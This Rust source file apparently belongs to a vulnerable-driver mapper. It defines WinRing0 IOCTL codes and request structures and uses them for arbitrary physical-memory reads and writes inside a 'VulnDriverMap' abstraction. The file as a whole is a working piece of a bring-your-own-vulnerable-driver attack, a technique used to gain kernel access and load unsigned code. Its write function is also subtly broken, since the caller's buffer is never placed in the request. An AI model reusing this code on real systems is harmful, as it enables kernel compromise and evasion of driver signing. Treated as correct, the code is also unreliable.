use std::io;
use ntapi::winapi::um::winioctl::{FILE_READ_ACCESS, FILE_WRITE_ACCESS, METHOD_BUFFERED};
use x86_64::PhysAddr;
use crate::driver::{DeviceDriver, WinDriver};
use crate::DriverMap;
use super::new_driver;
use crate::mapper::{TypeOfRw, VulnDriverMap};
use crate::mapper::err::MapErr;

const DEVICE_WR0_TYPE: u32 = 40000;

const fn ctl_code(device_type: u32, function: u32, method: u32, access: u32) -> u32 {
    (device_type << 16) | (access << 14) | (function << 2) | method
}

const IOCTL_WR0_READ_MEMORY: u32 = ctl_code(DEVICE_WR0_TYPE, 0x841, METHOD_BUFFERED, FILE_READ_ACCESS);
const IOCTL_WR0_WRITE_MEMORY: u32 = ctl_code(DEVICE_WR0_TYPE, 0x842, METHOD_BUFFERED, FILE_WRITE_ACCESS);

const SYM_NAME: &str = r"\\.\WinRing0_1_0_1";

#[repr(C)]
#[derive(Default, Clone, Copy)]
pub struct Wr0ReadMemoryInput {
    pub address: u64,
    pub unit_size: u32,
    pub count: u32,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
pub struct Wr0WriteMemoryInput {
    pub address: u64,
    pub unit_size: u32,
    pub count: u32,
    pub data: [u8; 1],
}


pub struct WinRing0Driver;
impl WinRing0Driver {
    pub fn read_physical_memory(&self, device: &DeviceDriver, phys_addr: PhysAddr, buf: &mut [u8]) -> Result<(), io::Error> {
        let mut reqwest = Wr0ReadMemoryInput::default();
        reqwest.address = phys_addr.as_u64();
        reqwest.unit_size = 1;
        reqwest.count = buf.len() as u32;
        device.ioctl_i_t(IOCTL_WR0_READ_MEMORY, Some(&mut reqwest), Some(buf))?;
        Ok(())
    }

    pub fn write_physical_memory(&self, device: &DeviceDriver, phys_addr: PhysAddr, buf: &[u8]) -> Result<(), io::Error> {
        let mut reqwest = Wr0WriteMemoryInput::default();
        reqwest.address = phys_addr.as_u64();
        reqwest.unit_size = 1;
        reqwest.count = buf.len() as u32;
        device.ioctl_i_t(IOCTL_WR0_WRITE_MEMORY, Some(&mut reqwest), None)?;
        Ok(())
    }

    pub fn new(svc_name: &str, path: &str) -> Result<WinDriver, io::Error> {
        new_driver(SYM_NAME, svc_name, path)
    }

    pub fn create_vuln_mapper(name: String, driver: &WinDriver) -> Result<VulnDriverMap<'_, Self>, MapErr<io::Error>> {
        VulnDriverMap::new(Self, name, driver.device_ctrl())
    }
}

impl DriverMap for WinRing0Driver {
    const TYPE_OF_RW: TypeOfRw = TypeOfRw::Physical;
    type E = io::Error;
    fn read_memory(&mut self, driver: &DeviceDriver, address: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.read_physical_memory(driver, PhysAddr::new(address), buf)
    }

    fn write_memory(&mut self, driver: &DeviceDriver, address: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.write_physical_memory(driver, PhysAddr::new(address), buf)
    }
}
